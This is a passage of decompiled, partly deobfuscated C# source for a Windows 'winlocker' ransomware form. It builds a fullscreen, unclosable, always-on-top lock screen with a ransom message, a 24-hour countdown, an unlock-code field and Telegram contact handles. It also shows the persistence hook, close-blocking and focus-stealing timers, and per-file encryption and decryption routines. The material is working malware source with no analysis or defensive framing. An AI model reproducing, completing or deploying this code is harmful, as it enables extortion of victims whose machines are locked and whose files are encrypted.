		CallProxy.Targets[361 /*Text=*/](this.ransomMessageLabel, "Windows is locked. All your files are encrypted.\r\nThere is no way around it: reinstalling destroys your files.\r\nContact us on Telegram to receive the access code.");
		CallProxy.Targets[335 /*TextAlign=*/](this.ransomMessageLabel, ContentAlignment.MiddleCenter);
		CallProxy.Targets[210 /*BackColor=*/](this.codeTextBox, CallProxy.Targets[323 /*Color.FromArgb*/](1, 1, 1));
		CallProxy.Targets[191 /*BorderStyle=*/](this.codeTextBox, BorderStyle.None);
		CallProxy.Targets[297 /*Font=*/](this.codeTextBox, CallProxy.Targets[333 /*new Font*/]("Segoe UI", 10.86792f, FontStyle.Regular, GraphicsUnit.Point, 0));
		CallProxy.Targets[27 /*ForeColor=*/](this.codeTextBox, CallProxy.Targets[185]());
		CallProxy.Targets[213 /*ImeMode=*/](this.codeTextBox, ImeMode.NoControl);
		CallProxy.Targets[458 /*Location=*/](this.codeTextBox, CallProxy.Targets[444 /*new Point*/](3, 27));
		CallProxy.Targets[11](this.codeTextBox, true);
		CallProxy.Targets[30 /*Name=*/](this.codeTextBox, "textBox1");
		CallProxy.Targets[462 /*Size=*/](this.codeTextBox, CallProxy.Targets[279 /*new Size*/](541, 32));
		CallProxy.Targets[53 /*TabIndex=*/](this.codeTextBox, 2);
		CallProxy.Targets[373 /*TextAlign=*/](this.codeTextBox, HorizontalAlignment.Center);
		CallProxy.Targets[412 /*Anchor=*/](this.messagePanel, AnchorStyles.None);
		CallProxy.Targets[210 /*BackColor=*/](this.messagePanel, CallProxy.Targets[59]());
		CallProxy.Targets[117 /*Controls*/](this.messagePanel).Add(this.channelLabelLabel);
		CallProxy.Targets[117 /*Controls*/](this.messagePanel).Add(this.operatorHandleLabel);
		CallProxy.Targets[117 /*Controls*/](this.messagePanel).Add(this.contactPromptLabel);
		CallProxy.Targets[117 /*Controls*/](this.messagePanel).Add(this.ransomMessageLabel);
		CallProxy.Targets[458 /*Location=*/](this.messagePanel, CallProxy.Targets[444 /*new Point*/](226, 246));
		CallProxy.Targets[30 /*Name=*/](this.messagePanel, "panel1");
		CallProxy.Targets[462 /*Size=*/](this.messagePanel, CallProxy.Targets[279 /*new Size*/](549, 126));
		CallProxy.Targets[53 /*TabIndex=*/](this.messagePanel, 4);
		CallProxy.Targets[187 /*AutoSize=*/](this.channelLabelLabel, true);
		CallProxy.Targets[210 /*BackColor=*/](this.channelLabelLabel, CallProxy.Targets[108]());
		CallProxy.Targets[297 /*Font=*/](this.channelLabelLabel, CallProxy.Targets[375 /*new Font*/]("Consolas", 8.150944f));
		CallProxy.Targets[27 /*ForeColor=*/](this.channelLabelLabel, CallProxy.Targets[323 /*Color.FromArgb*/](255, 196, 110));
		CallProxy.Targets[458 /*Location=*/](this.channelLabelLabel, CallProxy.Targets[444 /*new Point*/](430, 103));
		CallProxy.Targets[30 /*Name=*/](this.channelLabelLabel, "label6");
		CallProxy.Targets[462 /*Size=*/](this.channelLabelLabel, CallProxy.Targets[279 /*new Size*/](79, 17));
		CallProxy.Targets[53 /*TabIndex=*/](this.channelLabelLabel, 4);
		CallProxy.Targets[361 /*Text=*/](this.channelLabelLabel, "(Telegram)");
		CallProxy.Targets[187 /*AutoSize=*/](this.operatorHandleLabel, true);
		CallProxy.Targets[210 /*BackColor=*/](this.operatorHandleLabel, CallProxy.Targets[108]());
		CallProxy.Targets[297 /*Font=*/](this.operatorHandleLabel, CallProxy.Targets[375 /*new Font*/]("Consolas", 8.150944f));
		CallProxy.Targets[27 /*ForeColor=*/](this.operatorHandleLabel, CallProxy.Targets[323 /*Color.FromArgb*/](255, 196, 110));
		CallProxy.Targets[458 /*Location=*/](this.operatorHandleLabel, CallProxy.Targets[444 /*new Point*/](328, 103));
		CallProxy.Targets[30 /*Name=*/](this.operatorHandleLabel, "label5");
		CallProxy.Targets[462 /*Size=*/](this.operatorHandleLabel, CallProxy.Targets[279 /*new Size*/](86, 17));
		CallProxy.Targets[53 /*TabIndex=*/](this.operatorHandleLabel, 3);
		CallProxy.Targets[361 /*Text=*/](this.operatorHandleLabel, "@AntiBurzui");
		CallProxy.Targets[187 /*AutoSize=*/](this.contactPromptLabel, true);
		CallProxy.Targets[210 /*BackColor=*/](this.contactPromptLabel, CallProxy.Targets[108]());
		CallProxy.Targets[297 /*Font=*/](this.contactPromptLabel, CallProxy.Targets[375 /*new Font*/]("Consolas", 8.150944f));
		CallProxy.Targets[27 /*ForeColor=*/](this.contactPromptLabel, CallProxy.Targets[323 /*Color.FromArgb*/](255, 196, 110));
		CallProxy.Targets[458 /*Location=*/](this.contactPromptLabel, CallProxy.Targets[444 /*new Point*/](38, 103));
		CallProxy.Targets[30 /*Name=*/](this.contactPromptLabel, "label4");
		CallProxy.Targets[462 /*Size=*/](this.contactPromptLabel, CallProxy.Targets[279 /*new Size*/](184, 17));
		CallProxy.Targets[53 /*TabIndex=*/](this.contactPromptLabel, 2);
		CallProxy.Targets[361 /*Text=*/](this.contactPromptLabel, "To get the code, contact:");
		CallProxy.Targets[366 /*Timer.Enabled=*/](this.designerTimer, true);
		CallProxy.Targets[334 /*Timer.Interval=*/](this.designerTimer, 1000);
		CallProxy.Targets[9](this.eventLog, this);
		CallProxy.Targets[187 /*AutoSize=*/](this.countdownLabel, true);
		CallProxy.Targets[210 /*BackColor=*/](this.countdownLabel, CallProxy.Targets[108]());
		CallProxy.Targets[297 /*Font=*/](this.countdownLabel, CallProxy.Targets[333 /*new Font*/]("Consolas", 19.69811f, FontStyle.Regular, GraphicsUnit.Point, 0));
		CallProxy.Targets[27 /*ForeColor=*/](this.countdownLabel, CallProxy.Targets[252]());
		CallProxy.Targets[458 /*Location=*/](this.countdownLabel, CallProxy.Targets[444 /*new Point*/](73, 16));
		CallProxy.Targets[30 /*Name=*/](this.countdownLabel, "label2");
		CallProxy.Targets[462 /*Size=*/](this.countdownLabel, CallProxy.Targets[279 /*new Size*/](147, 38));
		CallProxy.Targets[53 /*TabIndex=*/](this.countdownLabel, 3);
		CallProxy.Targets[361 /*Text=*/](this.countdownLabel, "24:00:00");
		CallProxy.Targets[335 /*TextAlign=*/](this.countdownLabel, ContentAlignment.MiddleCenter);
		CallProxy.Targets[412 /*Anchor=*/](this.countdownPanel, AnchorStyles.None);
		CallProxy.Targets[210 /*BackColor=*/](this.countdownPanel, CallProxy.Targets[59]());
		CallProxy.Targets[117 /*Controls*/](this.countdownPanel).Add(this.countdownLabel);
		CallProxy.Targets[458 /*Location=*/](this.countdownPanel, CallProxy.Targets[444 /*new Point*/](356, 89));
		CallProxy.Targets[30 /*Name=*/](this.countdownPanel, "panel3");
		CallProxy.Targets[462 /*Size=*/](this.countdownPanel, CallProxy.Targets[279 /*new Size*/](288, 65));
		CallProxy.Targets[53 /*TabIndex=*/](this.countdownPanel, 6);
		CallProxy.Targets[412 /*Anchor=*/](this.idLabel, AnchorStyles.Bottom | AnchorStyles.Left);
		CallProxy.Targets[187 /*AutoSize=*/](this.idLabel, true);
		CallProxy.Targets[210 /*BackColor=*/](this.idLabel, CallProxy.Targets[108]());
		CallProxy.Targets[27 /*ForeColor=*/](this.idLabel, CallProxy.Targets[185]());
		CallProxy.Targets[458 /*Location=*/](this.idLabel, CallProxy.Targets[444 /*new Point*/](12, 525));
		CallProxy.Targets[30 /*Name=*/](this.idLabel, "labelId");
		CallProxy.Targets[462 /*Size=*/](this.idLabel, CallProxy.Targets[279 /*new Size*/](26, 15));
		CallProxy.Targets[53 /*TabIndex=*/](this.idLabel, 7);
		CallProxy.Targets[361 /*Text=*/](this.idLabel, "ID: ");
		CallProxy.Targets[412 /*Anchor=*/](this.inputPanel, AnchorStyles.None);
		CallProxy.Targets[210 /*BackColor=*/](this.inputPanel, CallProxy.Targets[59]());
		CallProxy.Targets[117 /*Controls*/](this.inputPanel).Add(this.codePromptLabel);
		CallProxy.Targets[117 /*Controls*/](this.inputPanel).Add(this.codeTextBox);
		CallProxy.Targets[458 /*Location=*/](this.inputPanel, CallProxy.Targets[444 /*new Point*/](226, 378));
		CallProxy.Targets[30 /*Name=*/](this.inputPanel, "panel4");
		CallProxy.Targets[462 /*Size=*/](this.inputPanel, CallProxy.Targets[279 /*new Size*/](549, 83));
		CallProxy.Targets[53 /*TabIndex=*/](this.inputPanel, 5);
		CallProxy.Targets[210 /*BackColor=*/](this.codePromptLabel, CallProxy.Targets[108]());
		CallProxy.Targets[297 /*Font=*/](this.codePromptLabel, CallProxy.Targets[375 /*new Font*/]("Consolas", 8.150944f));
		CallProxy.Targets[27 /*ForeColor=*/](this.codePromptLabel, CallProxy.Targets[185]());
		CallProxy.Targets[458 /*Location=*/](this.codePromptLabel, CallProxy.Targets[444 /*new Point*/](0, 5));
		CallProxy.Targets[30 /*Name=*/](this.codePromptLabel, "label7");
		CallProxy.Targets[462 /*Size=*/](this.codePromptLabel, CallProxy.Targets[279 /*new Size*/](549, 15));
		CallProxy.Targets[53 /*TabIndex=*/](this.codePromptLabel, 5);
		CallProxy.Targets[361 /*Text=*/](this.codePromptLabel, "Enter the unlock code:");
		CallProxy.Targets[335 /*TextAlign=*/](this.codePromptLabel, ContentAlignment.MiddleCenter);
		CallProxy.Targets[412 /*Anchor=*/](this.headlineLabel, AnchorStyles.None);
		CallProxy.Targets[210 /*BackColor=*/](this.headlineLabel, CallProxy.Targets[108]());
		CallProxy.Targets[297 /*Font=*/](this.headlineLabel, CallProxy.Targets[333 /*new Font*/]("Consolas", 10.18868f, FontStyle.Regular, GraphicsUnit.Point, 0));
		CallProxy.Targets[27 /*ForeColor=*/](this.headlineLabel, CallProxy.Targets[252]());
		CallProxy.Targets[458 /*Location=*/](this.headlineLabel, CallProxy.Targets[444 /*new Point*/](380, 220));
		CallProxy.Targets[30 /*Name=*/](this.headlineLabel, "label8");
		CallProxy.Targets[462 /*Size=*/](this.headlineLabel, CallProxy.Targets[279 /*new Size*/](240, 22));
		CallProxy.Targets[53 /*TabIndex=*/](this.headlineLabel, 5);
		CallProxy.Targets[361 /*Text=*/](this.headlineLabel, "Your files are locked!");
		CallProxy.Targets[335 /*TextAlign=*/](this.headlineLabel, ContentAlignment.MiddleCenter);
		CallProxy.Targets[412 /*Anchor=*/](this.channelLinkLabel, AnchorStyles.Bottom | AnchorStyles.Right);
		CallProxy.Targets[187 /*AutoSize=*/](this.channelLinkLabel, true);
		CallProxy.Targets[210 /*BackColor=*/](this.channelLinkLabel, CallProxy.Targets[108]());
		CallProxy.Targets[297 /*Font=*/](this.channelLinkLabel, CallProxy.Targets[375 /*new Font*/]("Consolas", 8.150944f));
		CallProxy.Targets[27 /*ForeColor=*/](this.channelLinkLabel, CallProxy.Targets[323 /*Color.FromArgb*/](255, 196, 110));
		CallProxy.Targets[458 /*Location=*/](this.channelLinkLabel, CallProxy.Targets[444 /*new Point*/](892, 525));
		CallProxy.Targets[30 /*Name=*/](this.channelLinkLabel, "labelLink");
		CallProxy.Targets[462 /*Size=*/](this.channelLinkLabel, CallProxy.Targets[279 /*new Size*/](107, 17));
		CallProxy.Targets[53 /*TabIndex=*/](this.channelLinkLabel, 8);
		CallProxy.Targets[361 /*Text=*/](this.channelLinkLabel, "t.me/KernX_Lab");
		CallProxy.Targets[358 /*AutoScaleDimensions=*/](this, CallProxy.Targets[182 /*new SizeF*/](6f, 13f));
		CallProxy.Targets[176 /*AutoScaleMode=*/](this, AutoScaleMode.Font);
		CallProxy.Targets[210 /*BackColor=*/](this, CallProxy.Targets[59]());
		CallProxy.Targets[62 /*ClientSize=*/](this, CallProxy.Targets[279 /*new Size*/](1000, 547));
		CallProxy.Targets[103 /*ControlBox=*/](this, false);
		CallProxy.Targets[118 /*Controls*/](this).Add(this.headlineLabel);
		CallProxy.Targets[118 /*Controls*/](this).Add(this.channelLinkLabel);
		CallProxy.Targets[118 /*Controls*/](this).Add(this.inputPanel);
		CallProxy.Targets[118 /*Controls*/](this).Add(this.idLabel);
		CallProxy.Targets[118 /*Controls*/](this).Add(this.submitButton);
		CallProxy.Targets[118 /*Controls*/](this).Add(this.countdownPanel);
		CallProxy.Targets[118 /*Controls*/](this).Add(this.messagePanel);
		CallProxy.Targets[242 /*FormBorderStyle=*/](this, FormBorderStyle.None);
		CallProxy.Targets[47 /*Icon=*/](this, (Icon)CallProxy.Targets[307 /*GetObject*/](componentResourceManager, "$this.Icon"));
		CallProxy.Targets[31 /*Name=*/](this, "FormWinlocker");
		CallProxy.Targets[357 /*ShowIcon=*/](this, false);
		CallProxy.Targets[293 /*ShowInTaskbar=*/](this, false);
		CallProxy.Targets[361 /*Text=*/](this, "1");
		CallProxy.Targets[223 /*TopMost=*/](this, true);
		CallProxy.Targets[270 /*TransparencyKey=*/](this, CallProxy.Targets[59]());
		CallProxy.Targets[181 /*WindowState=*/](this, FormWindowState.Maximized);
		CallProxy.Targets[212 /*FormClosing+=*/](this, CallProxy.Targets[410 /*new FormClosingEventHandler*/](this, ldftn(OnFormClosing)));
		CallProxy.Targets[326 /*Load+=*/](this, CallProxy.Targets[179 /*new EventHandler*/](this, ldftn(OnFormLoad)));
		CallProxy.Targets[60 /*ResumeLayout*/](this.messagePanel, false);
		CallProxy.Targets[202 /*PerformLayout*/](this.messagePanel);
		CallProxy.Targets[204 /*EndInit*/](this.eventLog);
		CallProxy.Targets[60 /*ResumeLayout*/](this.countdownPanel, false);
		CallProxy.Targets[202 /*PerformLayout*/](this.countdownPanel);
		CallProxy.Targets[60 /*ResumeLayout*/](this.inputPanel, false);
		CallProxy.Targets[202 /*PerformLayout*/](this.inputPanel);
		CallProxy.Targets[61 /*ResumeLayout*/](this, false);
		CallProxy.Targets[203 /*PerformLayout*/](this);
	}

	// Token: 0x060000C4 RID: 196 RVA: 0x0016C000 File Offset: 0x0016A400
	[CompilerGenerated]
	private void OnSubmitButtonMouseEnter(object sender, EventArgs e)  // was BC14B69B
	{
		CallProxy.Targets[27 /*ForeColor=*/](this.submitButton, CallProxy.Targets[323 /*Color.FromArgb*/](255, 190, 90));
		CallProxy.Targets[66 /*FlatAppearance.BorderColor=*/](CallProxy.Targets[112 /*FlatAppearance*/](this.submitButton), CallProxy.Targets[323 /*Color.FromArgb*/](255, 190, 90));
	}

	// Token: 0x060000C5 RID: 197 RVA: 0x0016C084 File Offset: 0x0016A484
	[CompilerGenerated]
	private void OnSubmitButtonMouseLeave(object sender, EventArgs e)  // was 73201236
	{
		CallProxy.Targets[27 /*ForeColor=*/](this.submitButton, CallProxy.Targets[101]());
		CallProxy.Targets[66 /*FlatAppearance.BorderColor=*/](CallProxy.Targets[112 /*FlatAppearance*/](this.submitButton), CallProxy.Targets[101]());
	}

	// Token: 0x060000C6 RID: 198 RVA: 0x0016C0F0 File Offset: 0x0016A4F0
	[CompilerGenerated]
	private void OnCountdownTextChanged(string text)  // was C61A5F25
	{
		if (this.countdownLabel != null)
		{
			CallProxy.Targets[361 /*Text=*/](this.countdownLabel, text);
		}
	}

	// Token: 0x060000C7 RID: 199 RVA: 0x000025A7 File Offset: 0x000009A7
	[CompilerGenerated]
	private void PersistenceTask()  // was EA390AAD
	{
		this.InstallPersistence(this.isSafeMode);
	}

	// Token: 0x060000C8 RID: 200 RVA: 0x0016C120 File Offset: 0x0016A520
	[CompilerGenerated]
	private void EncryptTask()  // was 90B5FAB1
	{
		FormWinlocker.RunAtBelowNormalPriority(CallProxy.Targets[284 /*new Action*/](this, ldftn(EncryptAllFiles)));
	}

	// Token: 0x060000C9 RID: 201 RVA: 0x0016C14C File Offset: 0x0016A54C
	[CompilerGenerated]
	private void DecryptTask()  // was 078BF01C
	{
		FormWinlocker.RunAtBelowNormalPriority(CallProxy.Targets[284 /*new Action*/](this, ldftn(DecryptAllFiles)));
	}

	// Token: 0x060000CA RID: 202 RVA: 0x0016C178 File Offset: 0x0016A578
	[CompilerGenerated]
	private void OnSecondaryFormClosing(object sender, FormClosingEventArgs e)  // was FC1A570E
	{
		CallProxy.Targets[142 /*Cancel=*/](e, !this.allowClose);
	}

	// Token: 0x060000CB RID: 203 RVA: 0x000025EC File Offset: 0x000009EC
	[CompilerGenerated]
	private void OnFormResize(object sender, EventArgs e)  // was B9104B84
	{
		this.CenterControls();
	}

	// Token: 0x060000CC RID: 204 RVA: 0x000025F4 File Offset: 0x000009F4
	[CompilerGenerated]
	private void OnZOrderTimerTick(object sender, EventArgs e)  // was ED1C153E
	{
		this.KeepVideoBehindForm();
	}

	// Token: 0x060000CD RID: 205 RVA: 0x000025F4 File Offset: 0x000009F4
	[CompilerGenerated]
	private void OnFormActivated(object sender, EventArgs e)  // was 192717BA
	{
		this.KeepVideoBehindForm();
	}

	// Token: 0x060000CE RID: 206 RVA: 0x000025FC File Offset: 0x000009FC
	[CompilerGenerated]
	private void OnFocusTimerTick(object sender, EventArgs e)  // was E785CBBE
	{
		this.EnsureInputFocus();
	}

	// Token: 0x040000A3 RID: 163
	private static Mutex sessionMutex;  // was 25B1ED81

	// Token: 0x040000A4 RID: 164
	private readonly string victimId;  // was D2097CBA

	// Token: 0x040000A5 RID: 165
	private readonly string expectedUnlockCode;  // was 5FA2BA06

	// Token: 0x040000A6 RID: 166
	private readonly string userProfilePath = CallProxy.Targets[409 /*Environment.GetFolderPath*/](Environment.SpecialFolder.UserProfile);  // was F8BC0F00

	// Token: 0x040000A7 RID: 167
	private FileCipher cipher;  // was 3508CCB4

	// Token: 0x040000A8 RID: 168
	private readonly BackgroundComponent backgroundComponent = new BackgroundComponent();  // was 5CB58322

	// Token: 0x040000A9 RID: 169
	private CountdownTimer countdown;  // was 23B77F3B

	// Token: 0x040000AA RID: 170
	private readonly bool isSafeMode;  // was F304CA30

	// Token: 0x040000AB RID: 171
	private VideoBackgroundForm videoWindow;  // was D59C9A06

	// Token: 0x040000AC RID: 172
	private global::System.Windows.Forms.Timer zOrderTimer;  // was 5027CA10

	// Token: 0x040000AD RID: 173
	private global::System.Windows.Forms.Timer focusTimer;  // was 8E958A06

	// Token: 0x040000AE RID: 174
	private readonly List<Form> secondaryMonitorForms = new List<Form>();  // was 609A2211

	// Token: 0x040000AF RID: 175
	private bool allowClose;  // was B38430B6

	// Token: 0x040000B0 RID: 176
	private readonly Dictionary<Control, Point> originalControlPositions = new Dictionary<Control, Point>();  // was 44A08918

	// Token: 0x040000B1 RID: 177
	private int closeAttemptCount;  // was 76855485

	// Token: 0x040000B2 RID: 178
	private int wrongCodeCount;  // was 4A02D436

	// Token: 0x040000B3 RID: 179
	private bool isBusy;  // was 9F0AB60C

	// Token: 0x040000B4 RID: 180
	private const int CloseAttemptLimit = 3;  // was 04069302

	// Token: 0x040000B5 RID: 181
	private const int CloseMessageBase = 4;  // was 74BAC0BA

	// Token: 0x040000B6 RID: 182
	private const int WrongCodeLimit = 3;  // was 899C5717

	// Token: 0x040000B7 RID: 183
	private const int ZOrderTimerIntervalMs = 200;  // was C917DA23

	// Token: 0x040000B8 RID: 184
	private const int FocusTimerIntervalMs = 250;  // was CA91930A

	// Token: 0x040000B9 RID: 185
	private const int FilesPerThrottleStep = 32;  // was 22115A19

	// Token: 0x040000BA RID: 186
	private const uint SwpNoSize = 1U;  // was 0CB91CB6

	// Token: 0x040000BB RID: 187
	private const uint SwpNoMove = 2U;  // was 048016B9

	// Token: 0x040000BC RID: 188
	private const uint SwpNoActivate = 16U;  // was 851C4FAE

	// Token: 0x040000BD RID: 189
	private const uint GwHwndNext = 2U;  // was 5C309899

	// Token: 0x040000BE RID: 190
	private IContainer components;  // was 1226CF89

	// Token: 0x040000BF RID: 191
	private Button submitButton;  // was 07BCEE02

	// Token: 0x040000C0 RID: 192
	private CustomLabel ransomMessageLabel;  // was 141EE939

	// Token: 0x040000C1 RID: 193
	private TextBox codeTextBox;  // was 80981C12

	// Token: 0x040000C2 RID: 194
	private Panel messagePanel;  // was 6A1C94B3

	// Token: 0x040000C3 RID: 195
	private global::System.Windows.Forms.Timer designerTimer;  // was A88D2F0C

	// Token: 0x040000C4 RID: 196
	private EventLog eventLog;  // was 8911189F

	// Token: 0x040000C5 RID: 197
	private Panel countdownPanel;  // was B013EF1E

	// Token: 0x040000C6 RID: 198
	private CustomLabel countdownLabel;  // was B8114B00

	// Token: 0x040000C7 RID: 199
	private CustomLabel idLabel;  // was 223D30A6

	// Token: 0x040000C8 RID: 200
	private Panel inputPanel;  // was 683473A1

	// Token: 0x040000C9 RID: 201
	private CustomLabel operatorHandleLabel;  // was 0C98C686

	// Token: 0x040000CA RID: 202
	private CustomLabel contactPromptLabel;  // was B039CC2A

	// Token: 0x040000CB RID: 203
	private CustomLabel channelLabelLabel;  // was 4E17148A

	// Token: 0x040000CC RID: 204
	private CustomLabel codePromptLabel;  // was E686A6B1

	// Token: 0x040000CD RID: 205
	private CustomLabel headlineLabel;  // was FB084131

	// Token: 0x040000CE RID: 206
	private CustomLabel channelLinkLabel;  // was 5A2F2B26

	// Token: 0x02000014 RID: 20
	[CompilerGenerated]
	private sealed class EncryptWalkClosure  // was 04AE318B
	{
		// Token: 0x060000CF RID: 207 RVA: 0x0016BE04 File Offset: 0x0016A204
		public EncryptWalkClosure()  // was 04AE318B
		{
			CallProxy.Targets[324 /*object..ctor*/](this);
		}

		// Token: 0x060000D0 RID: 208 RVA: 0x001749C4 File Offset: 0x00172DC4
		internal void EncryptOne(string path)  // was DA9FEF94
		{
			if (FormWinlocker.ShouldSkipPath(path))
			{
				return;
			}
			try
			{
				this.form.cipher.EncryptFile(path);
			}
			catch (Exception ex)
			{
				Program.LogEvent(CallProxy.Targets[7 /*Concat4*/]("encrypt ", path, ": ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
			}
			int num = this.processedCount + 1;
			this.processedCount = num;
			FormWinlocker.ThrottleEveryNFiles(num);
		}

		// Token: 0x040000CF RID: 207
		public FormWinlocker form;  // was EABB069A

		// Token: 0x040000D0 RID: 208
		public int processedCount;  // was 2D1BBAA9

		// Token: 0x040000D1 RID: 209
		public Action<string> cachedCallback;  // was 609D26A8
	}

	// Token: 0x02000015 RID: 21
	[CompilerGenerated]
	private sealed class DecryptWalkClosure  // was 5E1D3C23
	{
		// Token: 0x060000D1 RID: 209 RVA: 0x0016BE04 File Offset: 0x0016A204
		public DecryptWalkClosure()  // was 5E1D3C23
		{
			CallProxy.Targets[324 /*object..ctor*/](this);
		}

		// Token: 0x060000D2 RID: 210 RVA: 0x00174A60 File Offset: 0x00172E60
		internal void DecryptOne(string path)  // was C896C894
		{
			if (FormWinlocker.ShouldSkipPath(path))
			{
				return;
			}
			try
			{
				this.form.cipher.DecryptFile(path);
			}
			catch (Exception ex)
			{
				Program.LogEvent(CallProxy.Targets[7 /*Concat4*/]("decrypt ", path, ": ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
			}
			int num = this.processedCount + 1;
			this.processedCount = num;
			FormWinlocker.ThrottleEveryNFiles(num);
		}

		// Token: 0x040000D2 RID: 210
		public FormWinlocker form;  // was 4E3CF439

		// Token: 0x040000D3 RID: 211
		public int processedCount;  // was D71F7B9E

		// Token: 0x040000D4 RID: 212
		public Action<string> cachedCallback;  // was 94A051BD
	}
}
